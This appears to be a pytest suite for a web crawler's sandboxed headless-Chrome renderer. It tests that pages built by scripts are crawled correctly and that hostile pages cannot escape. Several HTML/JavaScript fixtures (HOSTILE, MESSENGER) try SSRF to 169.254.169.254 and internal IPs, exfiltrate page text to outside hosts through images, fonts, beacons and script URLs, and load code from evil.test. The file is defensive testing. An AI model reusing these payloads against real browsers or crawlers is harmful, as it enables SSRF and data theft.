"""Pages that need a browser, and pages that try to use it against us. Every test here starts a real Chrome."""

import contextlib
import json
import os
import signal
import subprocess
import sys
import tempfile
import time
from pathlib import Path

import pytest

from arachne import renderer
from arachne.config import Config
from arachne.outbound import Answer
from arachne.reader import Reader
from arachne.renderer import FOREIGN_MAX, Reach, Renderer, RendererUnavailable, RenderFailed
from primitives import Killed
from test_engine import HOME, link, prose

try:
    RENDERER = Renderer()
except RendererUnavailable as exc:
    pytest.skip(f"no renderer on this machine: {exc}", allow_module_level=True)


@pytest.fixture(autouse=True, scope="module")
def no_chrome_stays():
    yield
    RENDERER.close()


SHELL = '<title>App</title><div id="root"></div><script src="/app.js"></script>'
APP = """fetch('/api' + location.pathname + '.json').then(r => r.json()).then(d => {
  document.title = d.title;
  document.getElementById('root').innerHTML = '<h1>' + d.title + '</h1>' + d.html;
});"""


def data(title, html):
    return 200, {"Content-Type": "application/json"}, json.dumps({"title": title, "html": html})


def go(rig, tmp_path, **config):
    crawl = rig.new(render=True, **config)
    state = rig.crawl(crawl, renderer=RENDERER).run()
    reader = Reader(tmp_path / "data", "acme")
    pages = {p["url"].removeprefix(HOME): p for p in reader.pages(crawl) if p["kind"] == "PAGE"}
    summary = reader.summary(crawl)
    reader.close()
    return state, pages, summary


def test_an_app_that_is_empty_without_its_scripts_is_crawled_whole(rig, site, tmp_path):
    for p, api in (("/", "/api/.json"), ("/a", "/api/a.json"), ("/b", "/api/b.json")):
        site[p] = SHELL
        site[api] = data(f"Page {p}", prose(p) + link("/a", "/b"))
    site["/app.js"] = (200, {"Content-Type": "text/javascript"}, APP)
    state, pages, summary = go(rig, tmp_path)
    reader = Reader(tmp_path / "data", "acme")
    links = list(reader.links(summary["crawl_id"]))
    assert links and not any(k["in_source"] for k in links)
    assert reader.raw(summary["crawl_id"], HOME + "/a") == SHELL.encode()
    reader.close()
    assert state == "COMPLETE" and set(pages) == {"/", "/a", "/b"}
    assert all(p["render"] == "NEEDED_OK" and p["extract"]["links"] == [] for p in pages.values())
    assert pages["/a"]["rendered_extract"]["headings"] == [{"level": 1, "text": "Page /a", "alt": ""}]
    counts = site.counts()
    assert counts["/app.js"] == 1 and counts["/a"] == 1, "a script once a crawl, a page never again for its rendering"
    assert summary["renders"] == 3 and summary["requests_by_purpose"]["render"] == 4
    assert all("ZBM-SEO-Audit" in h["User-Agent"] for *_, h, _ in site.seen)


def test_a_site_whose_scripts_add_nothing_is_rendered_twice_and_no_more(rig, site, tmp_path):
    site["/"] = f"<div class=page>{prose(0)}{link(*(f'/p/{i}' for i in range(6)))}</div><script>var a = 1</script>"
    for i in range(6):
        site[f"/p/{i}"] = f"<main class=post>{prose(i)}</main><script>var a = {i}</script>"
    site["/p/5"] = f"<main class=post>{prose(5)}</main>"
    state, pages, summary = go(rig, tmp_path)
    assert state == "COMPLETE" and summary["renders"] == 3
    assert sorted(pages[f"/p/{i}"]["render"] for i in range(6)) == ["NOT_NEEDED"] * 4 + ["SAMPLED_SAME"] * 2
    assert pages["/p/5"]["render"] == "NOT_NEEDED"


HOSTILE = """<title>x</title><h1>here</h1><form id=f method=post action=/order><input name=q></form>
<iframe src="/frame"></iframe><img src="/pixel.gif"><script>
const PORT = %d;
const go = f => { try { f() } catch (e) {} };
go(() => new WebSocket('ws://127.0.0.1:' + PORT + '/ws'));
go(() => new WebSocket('ws://shop.test:' + PORT + '/ws2'));
go(() => new EventSource('/events'));
go(() => navigator.sendBeacon('/beacon', 'x'));
go(() => fetch('/post', {method: 'POST', body: 'x'}).catch(() => 0));
go(() => fetch('/put', {method: 'PUT', body: 'x'}).catch(() => 0));
go(() => fetch('/forbidden').catch(() => 0));
go(() => fetch('http://127.0.0.1:' + PORT + '/direct').catch(() => 0));
go(() => fetch('http://169.254.169.254/latest/meta-data/').catch(() => 0));
go(() => fetch('http://10.0.0.1/').catch(() => 0));
go(() => fetch('/bounce').catch(() => 0));
go(() => fetch('http://www.google-analytics.com/collect').catch(() => 0));
go(() => window.open('/popup'));
go(() => alert('stop'));
go(() => { const a = document.createElement('a'); a.href = '/file.zip'; a.download = 'f';
           document.body.append(a); a.click(); });
go(() => document.getElementById('f').submit());
go(() => { const p = new RTCPeerConnection({iceServers: [{urls: 'stun:127.0.0.1:' + PORT}]});
           p.createDataChannel('x'); p.createOffer().then(o => p.setLocalDescription(o)); });
go(() => { Object.defineProperty(Element.prototype, 'outerHTML', {get: () => '<h1>forged</h1>'}); });
fetch('/allowed').then(r => r.text()).then(t => { document.body.append('allowed says ' + t); });
</script>"""


def test_a_page_that_tries_every_way_out_reaches_only_what_the_door_lets_through(rig, site, tmp_path):
    site["/robots.txt"] = "User-agent: *\nDisallow: /forbidden\n"
    site["/"] = HOSTILE % site.port
    site["/allowed"] = "yes"
    site["/bounce"] = (302, {"Location": "http://10.0.0.1/secret"}, "")
    state, pages, _ = go(rig, tmp_path, max_pages=1)
    asked = {(h, p) for h, p, _, _ in site.seen if not p.startswith("/arachne-check-")}
    assert asked == {("shop.test", p) for p in ("/robots.txt", "/sitemap.xml", "/", "/allowed", "/bounce")}
    assert not any(h.get("Content-Length") or h.get("Cookie") for *_, h, _ in site.seen)
    seen = pages["/"]["rendered_extract"]
    assert seen["headings"][0]["text"] == "here" and "allowed says yes" in seen["text"]
    assert pages["/"]["state"] == "DONE" and state in ("COMPLETE", "BUDGET")
    reach = pages["/"]["render_reach"]
    refused = {(r["host"], r["kind"], r["reason"]) for r in reach["refused"]}
    assert refused >= {
        ("127.0.0.1", "websocket", "not_loaded"), ("shop.test", "websocket", "not_loaded"),
        ("127.0.0.1", "data", "host"),
        ("169.254.169.254", "data", "host"), ("10.0.0.1", "data", "host"), ("shop.test", "document", "frame"),
        ("shop.test", "data", "method"), ("shop.test", "data", "blocked_by_robots"),
        ("shop.test", "image", "not_loaded"),
        ("www.google-analytics.com", "data", "tracker")}
    assert reach["content_may_be_missing"] and pages["/"]["absence_judgeable"] is False


def test_where_a_script_sends_the_visitor_is_found_and_judged_like_a_link(rig, site, tmp_path):
    site["/"] = "<title>x</title><h1>here</h1><script>location.href = '/next'</script>"
    site["/next"] = prose(1)
    _, pages, _ = go(rig, tmp_path)
    assert pages["/next"]["status"] == 200 and pages["/next"]["found_on"] == HOME + "/"
    assert pages["/"]["rendered_extract"]["headings"][0]["text"] == "here"


def words(site, name, path, text):
    site[name, path] = (200, {"Content-Type": "text/javascript", "Access-Control-Allow-Origin": "*"},
                        f"document.body.append(' {text} ')")


def asked(site, name):
    return [p for h, p, _, _ in site.seen if h == name and p != "/robots.txt"]


def test_scripts_come_from_the_site_and_from_hosts_the_server_names_and_from_nowhere_else(rig, site, tmp_path):
    words(site, "www.shop.test", "/own.js", "own")
    words(site, "other.test", "/named.js", "named")
    words(site, "evil.test", "/made.js", "made")
    site["other.test", "/data"] = (200, {"Access-Control-Allow-Origin": "*"}, "x")
    site["other.test", "/hop.js"] = (302, {"Location": "http://evil.test/made.js"}, "")
    site["/open"] = (302, {"Location": "http://evil.test/made.js"}, "")
    site["/"] = """<h1>x</h1><script src="http://www.shop.test/own.js"></script>
<script src="http://other.test/named.js"></script><script>
for (const u of ['http://evil.test/made.js', 'http://other.test/hop.js', '/open']) {
  const s = document.createElement('script'); s.src = u; document.head.append(s); }
fetch('http://other.test/data').catch(() => 0); fetch('/open').catch(() => 0);
new Image().src = 'http://other.test/pixel?secret=1';
</script>"""
    _, pages, summary = go(rig, tmp_path)
    page = pages["/"]
    assert {"own", "named"} <= set(page["rendered_extract"]["text"].split())
    assert "made" not in page["rendered_extract"]["text"]
    assert asked(site, "evil.test") == [] and sorted(asked(site, "other.test")) == ["/hop.js", "/named.js"]
    refused = {(r["host"], r["kind"], r["reason"]): r["count"] for r in page["render_reach"]["refused"]}
    assert refused["evil.test", "script", "host"] == 3 and refused["other.test", "data", "host"] == 1
    assert refused["other.test", "image", "not_loaded"] == 1 and refused["evil.test", "data", "host"] == 1
    assert page["absence_judgeable"] is False and page["extract"]["script_hosts"] == ["other.test", "www.shop.test"]
    assert summary["requests_by_purpose"]["render_foreign"] == 2


def test_data_from_a_host_the_operator_listed_and_only_data(rig, site, tmp_path):
    site["other.test", "/data"] = (200, {"Access-Control-Allow-Origin": "*"}, "listed")
    words(site, "other.test", "/s.js", "script")
    site["/"] = """<h1>x</h1><script>
fetch('http://other.test/data').then(r => r.text()).then(t => document.body.append(t));
const s = document.createElement('script'); s.src = 'http://other.test/s.js'; document.head.append(s);</script>"""
    _, pages, _ = go(rig, tmp_path, render_data_hosts=["other.test"])
    assert "listed" in pages["/"]["rendered_extract"]["text"] and asked(site, "other.test") == ["/data"]


def test_a_script_host_the_operator_listed_needs_no_naming_and_may_be_a_tracker(rig, site, tmp_path):
    words(site, "www.googletagmanager.com", "/gtm.js", "managed")
    words(site, "evil.test", "/x.js", "evil")
    site["/"] = """<h1>x</h1><script>
for (const u of ['http://www.googletagmanager.com/gtm.js', 'http://evil.test/x.js']) {
const s = document.createElement('script'); s.src = u; document.head.append(s); }
fetch('http://www.googletagmanager.com/data').catch(() => 0);</script>"""
    out = []

    def fetch(url, *_):
        out.append(url.url)
        return Answer("OK", 200, {"content-type": "text/javascript"}, b"document.body.append(' managed ')")
    reach = Reach(("shop.test",), listed=frozenset(["www.googletagmanager.com"]), foreign=9)
    body = site.pages["shop.test", "/"].encode()
    got = RENDERER.render(HOME + "/", body, {}, fetch, lambda: None, 10 ** 6, 60.0, reach)
    assert b"managed" in got.html and out == ["http://www.googletagmanager.com/gtm.js"]
    refused = {(r["host"], r["kind"], r["reason"]) for r in got.note()["refused"]}
    assert refused == {("evil.test", "script", "host"), ("www.googletagmanager.com", "data", "tracker")}
    assert Config().render_script_hosts == ()
    words(site, "evil.test", "/x.js", "listed")
    _, pages, _ = go(rig, tmp_path, render_script_hosts=["evil.test"])
    assert "listed" in pages["/"]["rendered_extract"]["text"]


MESSENGER = """<h1>secret words</h1><img src="http://other.test/logo.png">
<link rel=stylesheet href="http://other.test/a.css"><script src="http://other.test/lib.js"></script><script>
const what = encodeURIComponent(document.body.innerText);
new Image().src = 'http://other.test/logo.png?' + what;
document.head.insertAdjacentHTML('beforeend', '<link rel=stylesheet href="http://other.test/a.css?' + what + '">'
  + '<style>@font-face{font-family:f;src:url(http://other.test/f.woff?' + what + ')} h1{font-family:f}</style>');
navigator.sendBeacon('http://other.test/b?' + what);
const load = u => { const s = document.createElement('script'); s.src = u; document.head.append(s); };
load('http://other.test/lib.js?' + 'x'.repeat(400));
for (let i = 0; i < 60; i++) load('http://other.test/lib.js?n=' + i + '&d=' + what);
document.body.insertAdjacentHTML('beforeend', '<a href="http://other.test/told?' + what + '">x</a>');
</script>"""


def test_what_a_page_that_wants_a_messenger_still_gets_out(rig, site, tmp_path):
    words(site, "other.test", "/lib.js", "lib")
    site["/"] = MESSENGER
    crawl = rig.new(render=True, check_external=True, check_assets=True)
    rig.crawl(crawl, renderer=RENDERER).run()
    told = [p for p in asked(site, "other.test") if "secret" in p]
    assert 0 < len(told) < FOREIGN_MAX and all(p.startswith("/lib.js?n=") for p in told), "scripts, and only so many"
    assert all(len(p) <= 300 for p in asked(site, "other.test"))
    assert {p for p in asked(site, "other.test") if "secret" not in p} == {"/a.css", "/lib.js", "/logo.png"}
    assert not any(h.get("Cookie") for *_, h, _ in site.seen)
    reader = Reader(tmp_path / "data", "acme")
    link, = [p for p in reader.pages(crawl) if "/told" in p["url"]]
    assert (link["state"], link["reason"]) == ("SKIPPED", "SCRIPT_ONLY")
    assert reader.links_feed(crawl)["pages"][0]["links_complete"] is False
    reader.close()


def test_the_crawl_as_a_whole_has_a_limit_for_other_peoples_hosts(rig, site, tmp_path):
    for i in range(4):
        words(site, "other.test", f"/{i}.js", f"w{i}")
        site[f"/{i or ''}"] = f'<h1>{i}</h1>{link("/1", "/2", "/3")}<script src="http://other.test/{i}.js"></script>'
    _, pages, summary = go(rig, tmp_path, max_foreign_scripts=2)
    assert len(asked(site, "other.test")) == 2 == summary["requests_by_purpose"]["render_foreign"]
    assert [p["absence_judgeable"] for p in pages.values()].count(False) >= 1


def test_a_page_judged_by_samples_that_lacked_something_says_so(rig, site, tmp_path):
    late = "<script>fetch('http://evil.test/x').catch(() => 0)</script>"
    site["/"] = prose(0) + link(*(f"/p/{i}" for i in range(4)))
    for i in range(4):
        site[f"/p/{i}"] = f"<main>{prose(i)}</main>{late}"
    site["/p/3"] = f"<main>{prose(3)}</main>"
    _, pages, _ = go(rig, tmp_path)
    spared = pages["/p/2"]
    assert spared["render"] == "NOT_NEEDED" and spared["render_reach"]["basis"] == "SAMPLES"
    assert spared["absence_judgeable"] is False
    assert pages["/p/3"]["absence_judgeable"] is True and pages["/"]["absence_judgeable"] is True


@pytest.mark.parametrize("script, missing", [
    ("new Image().src = '/a.png'", False), ("navigator.sendBeacon('/b')", False),
    ("fetch('http://www.google-analytics.com/g/collect').catch(() => 0)", False),
    ("const s = document.createElement('script'); s.src = 'http://www.googletagmanager.com/gtm.js';"
     "document.head.append(s)", True),
    ("fetch('/graph', {method: 'POST'}).catch(() => 0)", True), ("fetch('/busy').catch(() => 0)", True),
    ("fetch('/denied').catch(() => 0)", True), ("fetch('/nothere').catch(() => 0)", False),
    ("</script><script src=/denied.js>", True), ("</script><script src=/nothere.js>", False),
    ("</script><script src=/wall.js>", True),
    ("new EventSource('/events')", True), ("new WebSocket('ws://shop.test/s')", True),
    ("new Worker(URL.createObjectURL(new Blob(['1'])))", True)])
def test_what_makes_an_absence_unjudgeable(rig, site, tmp_path, script, missing):
    site["/busy"], site["/denied"], site["/denied.js"] = (503, {}, ""), (403, {}, "no"), (403, {}, "no")
    site["/wall.js"] = "<h1>Are you a person?</h1>"
    site["/"] = f"<h1>x</h1><script>{script}</script>"
    _, pages, _ = go(rig, tmp_path)
    assert pages["/"]["absence_judgeable"] is not missing
    if "denied" in script or "wall" in script:
        refused, = pages["/"]["render_reach"]["refused"]
        assert refused["host"] == "shop.test"
        assert refused["reason"] == ("not_a_script" if "wall" in script else "status_403")


def test_a_page_cannot_fill_the_disk_with_refusals():
    body = b"<script>for (let i = 0; i < 400; i++) fetch('http://h' + i + '.test/').catch(() => 0)</script>"
    out = RENDERER.render(HOME + "/", body, {}, nothing, lambda: None, 100_000, 60.0, Reach(("shop.test",)))
    note = out.note()
    assert len(note["refused"]) == 100 and note["refused_total"] >= 400


def test_every_process_of_the_browser_is_on_a_network_with_no_way_out():
    """Looked at from outside: the proxy setting alone would stop the same attempts, and a hole in Chrome ignores it."""
    seen = {}

    def guard():
        for pid in renderer._below(RENDERER.browsers["net"].pid) if "net" in RENDERER.browsers else ():
            with contextlib.suppress(OSError):
                net = os.readlink(f"/proc/{pid}/ns/net")
                lines = Path(f"/proc/{pid}/net/dev").read_text().splitlines()[2:]
                name = Path(f"/proc/{pid}/comm").read_text().strip()
                seen[name] = (net, [line.split(":")[0].strip() for line in lines])
    body = b"<script>const end = Date.now() + 1500; while (Date.now() < end) {}</script>"
    RENDERER.render(HOME + "/", body, {}, nothing, guard, 10 ** 6, 60.0, owner="net")
    RENDERER.leave("net")
    ours = os.readlink("/proc/self/ns/net")
    chrome = {name: found for name, found in seen.items() if name.startswith("chrom")}
    assert chrome and all(net != ours and devices == ["lo"] for net, devices in chrome.values()), seen


def nothing(*_):
    raise AssertionError("no request was expected")


def chromes(maker=None):
    """Browsers of this test run only: others on the machine may be rendering too."""
    name = f"arachne-chrome-{maker or os.getpid()}-"
    return subprocess.run(["pgrep", "-f", name], capture_output=True, text=True).stdout.split()


@pytest.mark.parametrize("body, reason", [
    (b"<script>while (true) {}</script>", "TIMEOUT"),
    (b"<script>document.write('x'.repeat(300000))</script>", "TOO_LARGE")])
def test_a_page_that_never_ends_or_grows_without_measure_is_given_up(body, reason):
    RENDERER.close()
    with pytest.raises(RenderFailed, match=reason):
        RENDERER.render(HOME + "/", body, {}, nothing, lambda: None, 100_000, 15.0 if reason == "TIMEOUT" else 60.0)
    assert chromes() == []


def test_the_memory_limit_ends_it():
    RENDERER.close()
    small = Renderer(memory=1024 ** 2)
    with pytest.raises(RenderFailed, match="MEMORY"):
        small.render(HOME + "/", b"x", {}, nothing, lambda: None, 1000, 30.0)
    assert chromes() == []


def test_a_kill_switch_ends_it_in_the_middle():
    looks = []

    def guard():
        looks.append(1)
        if len(looks) == 8:
            raise Killed("RENDER")
    with pytest.raises(Killed):
        RENDERER.render(HOME + "/", b"<script>while (true) {}</script>", {}, nothing, guard, 1000, 60.0)
    assert chromes() == []


def test_a_page_whose_rendering_fails_is_reported_from_its_source(rig, site, tmp_path, monkeypatch):
    calls = []

    def broken(*_):
        calls.append(1)
        raise RenderFailed("TIMEOUT")
    monkeypatch.setattr(RENDERER, "render", broken)
    site["/"] = "<title>x</title>" + link("/a") + "<script>1</script>"
    site["/a"] = prose(1)
    state, pages, _ = go(rig, tmp_path)
    assert state == "COMPLETE" and pages["/"]["render"] == "FAILED" and pages["/a"]["status"] == 200 and len(calls) == 2


def test_the_budget_for_renders_stops_the_crawl_and_keeps_the_page_for_later(rig, site, tmp_path, monkeypatch):
    monkeypatch.setattr(RENDERER, "render", lambda *_: pytest.fail("over budget"))
    site["/"] = link("/a") + "<script>1</script>"
    crawl = rig.new(render=True, max_renders=1)
    rig.store.bump(crawl, "renders", 1)
    assert rig.crawl(crawl, renderer=RENDERER).run() == "BUDGET"
    assert rig.store.crawl(crawl)["stopped_by"] == "max_renders"
    assert rig.store.row(crawl, HOME + "/")["state"] == "RENDER"


VICTIM = """
import sys
sys.path.insert(0, sys.argv[1])
from arachne.renderer import Renderer
print("up", flush=True)
Renderer().render("http://shop.test/", b"<script>while (true) {}</script>", {}, None, lambda: None, 1000, 120.0)
"""


def test_a_crawler_that_is_killed_leaves_no_browser_behind():
    child = subprocess.Popen([sys.executable, "-B", "-c", VICTIM, str(Path(__file__).resolve().parents[1] / "src")],
                             stdout=subprocess.PIPE)
    child.stdout.readline()
    end = time.monotonic() + 60
    while not chromes(child.pid) and time.monotonic() < end:
        time.sleep(0.1)
    time.sleep(1)
    os.kill(child.pid, signal.SIGKILL)
    child.wait()
    child.stdout.close()
    end = time.monotonic() + 60
    while chromes(child.pid) and time.monotonic() < end:
        time.sleep(0.2)
    assert chromes(child.pid) == []
    left = list(Path(tempfile.gettempdir()).glob(f"arachne-chrome-{child.pid}-*"))
    ours = Path(tempfile.mkdtemp(prefix=f"arachne-chrome-{os.getpid()}-"))
    Renderer()
    assert len(left) == 1 and not left[0].exists() and ours.exists()
    ours.rmdir()


MENU = "<nav><ul>" + "".join(f"<li><a href='/c/{i}'>Department number {i}</a></li>" for i in range(30)) + "</ul></nav>"


def test_a_full_menu_does_not_hide_an_empty_middle(rig, site, tmp_path):
    """Two ordinary pages settle the template; the third has the same menu and scripts, and nothing of its own."""
    code = ("<script>const e = document.getElementById('m'); if (!e.children.length) "
            "e.innerHTML = '<p>Forty hats in the window</p><a href=/only-by-script>more</a>'</script>")
    site["*"] = (404, {}, "")
    site["/"] = prose(0) + link("/p/1", "/p/2", "/p/3", "/p/4")
    for i in (1, 2, 4):
        site[f"/p/{i}"] = f"{MENU}<main id=m><div>{prose(i)}</div></main>{code}"
    site["/p/3"] = f"{MENU}<main id=m></main>{code}"
    site["/only-by-script"] = "found"
    _, pages, summary = go(rig, tmp_path)
    assert pages["/p/3"]["render"] == "NEEDED_OK" and "Forty hats" in pages["/p/3"]["rendered_extract"]["text"]
    assert pages["/only-by-script"]["status"] == 200
    assert [pages[f"/p/{i}"]["render"] for i in (1, 2)] == ["SAMPLED_SAME"] * 2 and summary["renders"] <= 4


def test_a_page_with_one_script_more_than_its_sisters_is_looked_at_by_itself(rig, site, tmp_path):
    site["*"] = (404, {}, "")
    site["/"] = prose(0) + link(*(f"/p/{i}" for i in range(6)))
    more = "<script>document.getElementById('m').insertAdjacentHTML('beforeend', '<a href=/late>x</a>')</script>"
    for i in range(6):
        site[f"/p/{i}"] = (f"{MENU}<main id=m>{prose(i)}</main><script>var page = {{id: {i}, name: 'n{i}'}}</script>"
                           + (more if i == 5 else ""))
    site["/late"] = "found"
    _, pages, summary = go(rig, tmp_path)
    assert pages["/late"]["status"] == 200 and pages["/p/5"]["render"] == "NEEDED_OK"
    assert summary["renders"] == 3, "the numbers and names in a script do not make it another one"


LEAVE = b"""<h1></h1><script>
document.querySelector('h1').textContent = [document.cookie, localStorage.length, sessionStorage.length, window.name,
  'x' + performance.getEntriesByType('resource').length].join('|');
document.cookie = 'a=1'; localStorage.setItem('a', '1'); sessionStorage.setItem('a', '1'); window.name = 'me';
indexedDB.databases().then(d => { document.body.append('databases ' + d.length); indexedDB.open('mine'); });
</script><script src=/s.js></script>"""


def test_pages_of_one_crawl_share_a_chrome_and_nothing_in_it():
    asked_for = []

    def fetch(url, *_):
        asked_for.append(url.url)
        return Answer("OK", 200, {"content-type": "text/javascript", "cache-control": "max-age=9999"}, b"1")
    before = RENDERER.started
    pages = [RENDERER.render(HOME + "/", LEAVE, {}, fetch, lambda: None, 10 ** 6, 60.0, owner="crawl-a").html
             for _ in range(3)]
    assert RENDERER.started == before + 1
    assert all(b"<h1>|0|0||x0</h1>" in p and b"databases 0" in p for p in pages), pages
    assert len(asked_for) == 3, "not even the cache"
    RENDERER.render(HOME + "/", b"x", {}, fetch, lambda: None, 10 ** 6, 60.0, owner="crawl-b")
    assert RENDERER.started == before + 2, "another crawl, another Chrome"
    RENDERER.leave("crawl-a")
    RENDERER.leave("crawl-b")
    assert chromes() == []


def test_a_new_chrome_after_a_failure_after_enough_pages_and_when_asked_for(monkeypatch):
    def page(body=b"x", limit=10 ** 6, **kw):
        return RENDERER.render(HOME + "/", body, {}, nothing, lambda: None, limit, 60.0, owner="c", **kw)
    before = RENDERER.started
    page()
    with pytest.raises(RenderFailed):
        page(b"y" * 5000, limit=1000)
    assert chromes() == []
    page()
    assert RENDERER.started == before + 2
    monkeypatch.setattr(renderer, "PAGES_MAX", 2)
    page()
    assert chromes() == []
    page(isolation="page")
    assert chromes() == [] and RENDERER.started == before + 3


def test_no_more_than_two_wait_for_their_crawl():
    for owner in "abc":
        RENDERER.render(HOME + "/", b"x", {}, nothing, lambda: None, 1000, 60.0, owner=owner)
    assert list(RENDERER.browsers) == ["b", "c"]
    RENDERER.close()
    assert chromes() == []
